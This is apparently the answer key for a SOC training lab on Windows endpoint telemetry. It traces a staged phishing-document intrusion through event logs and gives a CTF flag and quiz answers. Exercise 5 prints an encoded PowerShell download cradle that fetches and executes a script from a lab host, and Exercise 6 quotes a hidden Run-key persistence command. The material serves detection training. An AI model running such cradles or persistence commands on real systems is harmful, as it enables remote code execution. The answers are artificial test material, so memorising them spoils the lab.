# Answers: Windows Endpoint Introduction

Course: SOC-200, Module 02

Worked solutions to `lab/README.md`. Commands are given for **Track B** (the `parse-samples.py` reader,
runs anywhere) with the **Track A** `Get-WinEvent` equivalent alongside, since the fields and answers are
identical. Run the Track B commands from `lab/scripts/`.

> The flag hidden in the scenario is **`SOC200{sb_l0g_reveals_the_downloader}`** (Exercise 5). It is
> fabricated lab data, not a real indicator.

---

## Exercise 1 — Prove the telemetry works

**Track B.** Find the benign test script block:

```
python3 parse-samples.py ../samples/powershell.xml --id 4104 --full
```

The first 4104 (EventRecordID 7731, 09:30:02) has:

```
  ScriptBlockText          Write-Output "hello soc200"
```

**Answer:** Event ID **4104** (PowerShell Script Block logging), `ScriptBlockText` = `Write-Output "hello
soc200"`.

**Track A.** After enabling the three switches and running the two test commands:

```powershell
# command-line capture present?
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} -MaxEvents 1 |
  ForEach-Object { ([xml]$_.ToXml()).Event.EventData.Data |
    Where-Object Name -in 'NewProcessName','CommandLine' }
# Sysmon alive?
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 1
# script block logged?
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -FilterXPath "*[System/EventID=4104]" -MaxEvents 5 |
  Where-Object { $_.Message -match 'hello soc200' }
```

The common failure: `CommandLine` is blank — you enabled *Process Creation* auditing but not the
`ProcessCreationIncludeCmdLine_Enabled` registry switch. Set it and re-test.

---

## Exercise 2 — First logon and its type

```
python3 parse-samples.py ../samples/security.xml --id 4624 --full
```

The earliest 4624 (08:58:07) targets `jsmith` with:

```
  TargetUserName           jsmith
  LogonType                2
  LogonProcessName         User32
  IpAddress                127.0.0.1
```

**Answer:** Event ID **4624**, **Logon Type 2 = Interactive**. Type 2 means the credentials were entered
at the console/keyboard of this machine (the `User32`/`winlogon.exe` logon process and loopback IP
confirm a local console logon), i.e. jsmith physically (or via the VM console) signed in — not remotely.

Track A equivalent: `.\query-events.ps1 -Kind Logon -Minutes 600` and read the earliest 4624.

---

## Exercise 3 — Password-guessing, then the success

Count the failures and read one:

```
python3 parse-samples.py ../samples/security.xml --id 4625
python3 parse-samples.py ../samples/security.xml --id 4625 --full   # read the fields
```

Four 4625 events (10:05:12–10:05:18), all identical in substance:

```
  TargetUserName  Administrator
  LogonType       3
  Status          0xc000006d
  SubStatus       0xc000006a
  IpAddress       10.10.10.50
  WorkstationName KALI
```

Then the success:

```
python3 parse-samples.py ../samples/security.xml --id 4624 --full
```

The 10:05:22 event: `TargetUserName Administrator`, `LogonType 3`, `IpAddress 10.10.10.50`.

**Answers:**
- (a) Target account: **`Administrator`** (local — `TargetDomainName WS01`).
- (b) **4 failed attempts**, Event ID **4625**.
- (c) SubStatus **`0xC000006A`** = **bad password** (the account exists and the name is right; only the
  password was wrong — contrast `0xC0000064` = no such user, `0xC0000234` = locked out). A string of bad-
  password failures against one *valid* account is online password guessing.
- (d) Source IP **10.10.10.50** (workstation name `KALI`).
- (e) The success is Event ID **4624**, **Logon Type 3 = Network** (SMB/NTLM from 10.10.10.50).

**Why it's the pivot:** the 4624 marks the moment the guessing *worked* and a session was established;
everything that session subsequently does on WS01 is attributable to that `TargetLogonId` (`0x9f22ab`), so
the investigation now follows that logon forward.

---

## Exercise 4 — The parent/child anomaly

```
python3 parse-samples.py ../samples/security.xml --id 4688 --full
python3 parse-samples.py ../samples/sysmon.xml   --id 1    --full
```

In the Security 4688 at 10:03:42:

```
  NewProcessName   ...\WindowsPowerShell\v1.0\powershell.exe
  NewProcessId     0x1a2c
  ProcessId        0x1018
  ParentProcessName ...\Office16\WINWORD.EXE
  CommandLine      powershell.exe -nop -w hidden -enc JAB3...
```

In the Sysmon ID 1 at 10:03:42:

```
  Image        ...\powershell.exe
  ProcessId    6700
  ParentImage  ...\Office16\WINWORD.EXE
  ParentCommandLine "...\WINWORD.EXE" /n "...\Invoice_4471.docm"
```

**Answers:**
- Parent image: **`WINWORD.EXE`**; child image: **`powershell.exe`**.
- Event IDs: Security **4688** *and* Sysmon **1** both record it.
- Why suspicious: Microsoft Word has no legitimate reason to spawn PowerShell; `winword.exe →
  powershell.exe` (here with `-nop -w hidden -enc`) is the canonical **malicious-document → execution**
  signature — a macro/exploit in the opened `.docm` launching a hidden, encoded shell.
- PID crosswalk: Security shows `NewProcessId` **`0x1a2c`** (hex); Sysmon shows `ProcessId` **`6700`**
  (decimal). `0x1a2c = 6700`, so both sources describe the **same** process.

---

## Exercise 5 — Decode what ran

Decode the `-enc` blob straight from the command line:

```
python3 parse-samples.py --decode JAB3ACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAgACQAdwAuAEQAbwB3AG4AbABvAGEAZABGAGkAbABlACgAJwBoAHQAdABwADoALwAvAHUAcABkAGEAdABlAHMALgBsAGEAYgAuAGwAbwBjAGEAbAA6ADgAMAA4ADAALwB1AC4AcABzADEAJwAsACAAIgAkAGUAbgB2ADoAQQBQAFAARABBAFQAQQBcAHUAcABkAGEAdABlAC4AcABzADEAIgApADsAIABJAEUAWAAgACgARwBlAHQALQBDAG8AbgB0AGUAbgB0ACAAIgAkAGUAbgB2ADoAQQBQAFAARABBAFQAQQBcAHUAcABkAGEAdABlAC4AcABzADEAIgAgAC0AUgBhAHcAKQAgACMAIABmAGwAYQBnACAAUwBPAEMAMgAwADAAewBzAGIAXwBsADAAZwBfAHIAZQB2AGUAYQBsAHMAXwB0AGgAZQBfAGQAbwB3AG4AbABvAGEAZABlAHIAfQA=
```

Output:

```
$w = New-Object System.Net.WebClient; $w.DownloadFile('http://updates.lab.local:8080/u.ps1', "$env:APPDATA\update.ps1"); IEX (Get-Content "$env:APPDATA\update.ps1" -Raw) # flag SOC200{sb_l0g_reveals_the_downloader}
```

Now find it independently in the PowerShell channel:

```
python3 parse-samples.py ../samples/powershell.xml --id 4104 --full
```

The second 4104 (10:03:42, EventRecordID 7902) `ScriptBlockText` is the **same** script.

**Answers:**
- (a) Decoded: a `System.Net.WebClient` downloader that fetches `http://updates.lab.local:8080/u.ps1`,
  saves it to `%APPDATA%\update.ps1`, and `IEX`-executes it — a download cradle.
- (b) Found independently as Event ID **4104** (Script Block logging).
- (c) The decoded command line and the 4104 text match.
- (d) Flag: **`SOC200{sb_l0g_reveals_the_downloader}`**.
- Why 4104 shows plaintext: the command line is only the base64 (UTF-16LE) the process was launched with,
  but Script Block logging records the script **after the PowerShell engine decodes/compiles it**, so it
  captures the real text the engine executed — which is exactly why defenders enable it.

Track A: decode in PowerShell with
`[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('<blob>'))`.

---

## Exercise 6 — Follow one process through Sysmon

Pull every Sysmon event sharing the powershell `ProcessGuid`:

```
python3 parse-samples.py ../samples/sysmon.xml --where 'ProcessGuid={b7e3f2a1-9f06-6938-0b00-000000000900}' --full
```

**Answers:**
- `ProcessGuid` = **`{b7e3f2a1-9f06-6938-0b00-000000000900}`** (PID 6700).
- (a) Sysmon **ID 22** DNS query: `QueryName` **`updates.lab.local`**, `QueryResults` resolves to
  **`10.10.10.50`** (`::ffff:10.10.10.50`).
- (b) Sysmon **ID 3** network connect: `DestinationIp` **`10.10.10.50`**, `DestinationPort` **`8080`**.
- (c) Sysmon **ID 11** file create: `TargetFilename`
  **`C:\Users\jsmith\AppData\Roaming\update.ps1`**.
- (d) Sysmon **ID 13** registry SetValue: `TargetObject`
  **`HKU\S-1-5-21-...-1114\Software\Microsoft\Windows\CurrentVersion\Run\Updater`**, `Details` =
  `powershell.exe -ep bypass -w hidden -f "...\update.ps1"` — a **Run-key** autostart
  (MITRE **T1547.001**).
- Join field: the shared **`ProcessGuid`** ties the process-create and all four follow-on events to one
  process (PIDs can be reused; the GUID cannot).

---

## Exercise 7 — Baselines that would surface this

Example answers (any two concrete, source-named statements earn it):

1. **Process lineage (Security 4688 / Sysmon 1):** "On workstations, `winword.exe`/`excel.exe`/`outlook.exe`
   never legitimately spawn `powershell.exe`, `cmd.exe`, `wscript.exe`, `mshta.exe` or `rundll32.exe`." The
   10:03:42 event violates this immediately.
2. **Outbound network by interpreters (Sysmon 3 / 22):** "`powershell.exe` does not make outbound network
   connections or DNS queries as part of normal user activity on this estate." The ID 3 connect to
   10.10.10.50:8080 and ID 22 lookup of `updates.lab.local` both break this.
3. **Autoruns (Sysmon 13):** "The set of values under `...\CurrentVersion\Run` is known and changes only via
   our software-deployment tooling; a shell writing a new Run value is anomalous."
4. **Logons (4625/4624):** "The local `Administrator` account is not used for type-3 network logons from
   workstation subnets" — the 10:05 burst-then-success from 10.10.10.50 stands out against it.

---

## Exercise 8 — Capstone timeline

Read everything in order:

```
python3 parse-samples.py ../samples/security.xml ../samples/sysmon.xml ../samples/powershell.xml
```

(`parse-samples.py` sorts chronologically across all files.) Reconstructed timeline:

| Time (UTC) | Source · ID | Meaning |
|---|---|---|
| 08:58:07 | Security 4624 (type 2) | `jsmith` logs on interactively at the console — benign baseline |
| 09:01–09:02 | Security 4688 / Sysmon 1 | `explorer.exe` → Outlook, Chrome — benign morning activity |
| 10:03:11 | Sysmon 1 | `explorer.exe` → `WINWORD.EXE` opening `Invoice_4471.docm` (phishing doc) |
| 10:03:42 | Security 4688 + Sysmon 1 | **`WINWORD.EXE` → `powershell.exe -enc`** (anomaly: doc → hidden shell) |
| 10:03:42 | PowerShell 4104 | decoded downloader (`WebClient.DownloadFile` + `IEX`) — flag `SOC200{sb_l0g_reveals_the_downloader}` |
| 10:03:43 | Sysmon 22 | that PowerShell resolves `updates.lab.local` → `10.10.10.50` |
| 10:03:44 | Sysmon 3 | that PowerShell connects to `10.10.10.50:8080` (C2/download) |
| 10:03:45 | Sysmon 11 | drops `C:\Users\jsmith\AppData\Roaming\update.ps1` |
| 10:03:46 | Sysmon 13 | writes `...\CurrentVersion\Run\Updater` (persistence) |
| 10:05:12–18 | Security 4625 ×4 | password-guessing the local `Administrator` from `10.10.10.50` (bad-password) |
| 10:05:22 | Security 4624 (type 3) + 4672 | guess succeeds — network logon as `Administrator`, special privileges assigned |

**Two attacker objectives (Module 01 phases):**
- The **10:03 cluster** is **Initial Access → Execution → Persistence**: a malicious document executes a
  PowerShell downloader and installs a Run-key autostart.
- The **10:05 cluster** is **Credential Access / Lateral-movement attempt**: online password guessing
  against the local administrator, succeeding into a privileged network logon.

**Same actor? Be honest.** The telemetry **suggests** one operation — the second cluster's source IP
`10.10.10.50` is the *same host the first cluster's PowerShell beaconed to* at 10:03:44, which is a strong
correlating link, and the two clusters are two minutes apart on the same victim. But the samples do **not
prove** a single actor: the 4625/4624 events carry no process or user link back to the 10:03 PowerShell,
and an IP can be shared or spoofed. The honest finding is "very likely the same operation, pivoting from
the beaconed-to host, pending corroboration" — exactly the kind of qualified conclusion a SOC writes, not
a certainty.

---

## Self-check quiz

1. You enabled Process Creation auditing but 4688 command lines are blank. What one setting is missing?
2. What does Logon Type **3** mean, and how does it differ from Type **10**?
3. SubStatus `0xC000006A` vs `0xC0000064` on a 4625 — what does each tell you?
4. Which channel holds Sysmon events, and which single field joins all events caused by one process?
5. A PowerShell command line ends `-enc SQBFAFgA…`. Which encoding is the base64 of, and which log shows
   the decoded script?
6. Give one normal and one suspicious parent for `powershell.exe`.
7. Which Sysmon Event ID records a Run-key persistence write, and what MITRE technique is that?
8. Why forward events off the endpoint, and which Event ID flags that the local Security log was cleared?
9. In the samples, what IP links the 10:03 execution cluster to the 10:05 credential-guessing cluster?
10. Why is Sysmon ID 1 often more useful than Security 4688 for process analysis? Name two fields it adds.

### Quiz answers

1. The registry switch `ProcessCreationIncludeCmdLine_Enabled` (GPO: *Include command line in process
   creation events*).
2. Type 3 = **network** logon (SMB/WinRM/service auth, the staple of lateral movement); Type 10 =
   **RemoteInteractive** (RDP, a full remote desktop session).
3. `0xC000006A` = correct username, **bad password** (guessing a real account); `0xC0000064` = **user does
   not exist** (name enumeration / spray against wrong names).
4. `Microsoft-Windows-Sysmon/Operational`; the join field is **`ProcessGuid`**.
5. Base64 of **UTF-16LE** text; the decoded script appears in **PowerShell 4104** (Script Block logging).
6. Normal: `explorer.exe` (an admin opened a prompt) or an automation parent like a scheduled task;
   suspicious: `winword.exe`/`outlook.exe`/`w3wp.exe`.
7. Sysmon **ID 13** (RegistryEvent SetValue); MITRE **T1547.001** (Registry Run Keys / Startup Folder).
8. So clearing the local log (and other on-host tampering) does not destroy the evidence — a central copy
   survives; the "log cleared" event is Security **1102**.
9. **`10.10.10.50`** — the host the 10:03 PowerShell connected to (Sysmon ID 3) is the source of the 10:05
   4625/4624 logon attempts.
10. Sysmon ID 1 is written by a driver, is richer, and uses a stable `ProcessGuid`; added fields include
    **`Hashes`**, **`ParentImage`/`ParentCommandLine`**, **`OriginalFileName`**, **`IntegrityLevel`**, and
    **`User`** (any two).
